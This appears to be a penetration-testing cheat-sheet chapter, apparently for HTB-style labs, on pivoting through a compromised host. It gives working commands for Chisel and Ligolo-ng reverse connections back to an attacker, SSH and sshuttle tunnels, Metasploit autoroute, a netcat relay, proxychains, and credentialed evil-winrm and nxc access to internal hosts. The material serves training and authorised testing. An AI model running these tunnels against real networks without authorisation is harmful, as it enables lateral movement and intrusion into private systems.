# 09 · Pivoting & Tunneling

> Phase goal: Route traffic through a compromised host to reach otherwise
> inaccessible network segments.
> Diagram every network segment as you discover it.

---

## Methodology

```
1. Identify network interfaces on compromised host — ip a / ipconfig
2. Identify internal hosts — ping sweep, nmap through pivot
3. Choose pivot method based on what's available
4. Set up tunnel → verify connectivity → enumerate new segment
5. Repeat for each new network discovered
```

---

## Network Discovery

```bash
# Linux — identify interfaces
ip a
ip route
cat /etc/hosts

# Ping sweep (Linux)
for i in $(seq 1 254); do ping -c1 -W1 172.16.1.$i | grep "64 bytes" & done

# With nmap through pivot
nmap -sn 172.16.1.0/24

# Windows
ipconfig /all
route print
arp -a
```

---

## Chisel (Most Reliable)

```bash
# Attacker — start server
./chisel server -p 8000 --reverse

# Target — connect back; R:socks opens a reverse SOCKS proxy on the attacker (127.0.0.1:1080 by default)
./chisel client $HOST:8000 R:socks
```

Point proxychains at it:

```bash
# /etc/proxychains4.conf → add at bottom:
socks5 127.0.0.1 1080
```

```bash
proxychains nmap -sT -Pn 172.16.1.10
proxychains evil-winrm -i 172.16.1.10 -u <user> -p <pass>
proxychains nxc smb 172.16.1.10 -u <user> -p <pass>

# Port forward — specific port only. Syntax: R:<local_bind_port>:<dest_host>:<dest_port>
# Target
./chisel client $HOST:8000 R:8888:172.16.1.10:80
# Access via attacker localhost:8888
```

---

## SSH Tunneling

```bash
# Dynamic SOCKS proxy (if SSH creds available on pivot)
ssh -D 1080 -f -N <user>@$PIVOT

# Local port forward — access internal service
ssh -L 8888:172.16.1.10:80 <user>@$PIVOT
# Now access http://127.0.0.1:8888

# Remote port forward — expose attacker port to target network
ssh -R 4444:127.0.0.1:4444 <user>@$PIVOT

# Chain of tunnels
ssh -L 8888:172.16.2.10:80 -J <user>@$PIVOT1 <user>@$PIVOT2
```

---

## Ligolo-ng (Clean, Low Detection)

```bash
# Attacker — start proxy
./proxy -selfcert -laddr 0.0.0.0:11601

# Target — connect agent
./agent -connect $HOST:11601 -ignore-cert
```

Before `start` will route anywhere, the attacker needs a TUN interface — this step gets missed and is why routes silently fail:

```bash
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
```

Then, in the ligolo-ng proxy console:

```
session         # select session
ifconfig        # view interfaces on target
start           # start tunnel
```

```bash
# Add route on attacker — now the interface exists
sudo ip route add 172.16.1.0/24 dev ligolo

# Reach internal network directly — no proxychains needed
nmap -sT 172.16.1.0/24
```

For a subnet the agent itself can't reach directly (double pivot), add it in the console instead: `add route 172.16.1.0/24 via <pivot_session_name>`.

---

## sshuttle (Simple, Transparent)

```bash
# Route entire subnet through SSH pivot
sshuttle -r <user>@$PIVOT 172.16.1.0/24

# With SSH key
sshuttle -r <user>@$PIVOT --ssh-cmd "ssh -i id_rsa" 172.16.1.0/24
```

---

## Metasploit Pivoting

```bash
# After getting meterpreter on pivot host
run post/multi/manage/autoroute

# Add route manually
route add 172.16.1.0/24 <session_id>

# SOCKS proxy via msf
use auxiliary/server/socks_proxy
set SRVPORT 1080
set VERSION 5
run

# Then use proxychains
```

---

## Port Forwarding Without Tools

```bash
# Netcat relay (if nc available)
# On pivot — relay port 8080 to internal host:80
nc -lvnp 8080 | nc 172.16.1.10 80

# SSH built-in — if SSH accessible on pivot
ssh -L 0.0.0.0:8080:172.16.1.10:80 -N <user>@localhost
```

---

## Proxychains Config

```bash
# /etc/proxychains4.conf
strict_chain        # fail if proxy unavailable
#dynamic_chain      # skip unavailable proxies
proxy_dns           # DNS through proxy

[ProxyList]
socks5 127.0.0.1 1080    # chisel / SSH dynamic

# Test
proxychains curl http://172.16.1.10
proxychains nmap -sT -Pn -p 80,443,22,445 172.16.1.10
```

---

## Network Diagram Template

```
[Attacker]
    |
    | VPN / HTB tunnel
    |
[Target Network 10.129.x.x]
    |
[PIVOT HOST 10.129.x.x / 172.16.1.x]
    |
[Internal Network 172.16.1.0/24]
    |-- 172.16.1.10 (DC01)
    |-- 172.16.1.20 (FILE01)
    |-- 172.16.1.30 (WEB01)
```

---

## Checklist — Pivoting Complete?

- [ ] All interfaces on pivot host identified
- [ ] Internal network segments mapped
- [ ] Tunnel established and tested
- [ ] Internal host enumeration complete via tunnel
- [ ] Network diagram drawn in Obsidian / Excalidraw
- [ ] Each internal host approached with full recon cycle

---

*[← Back to Index](./README.md)*
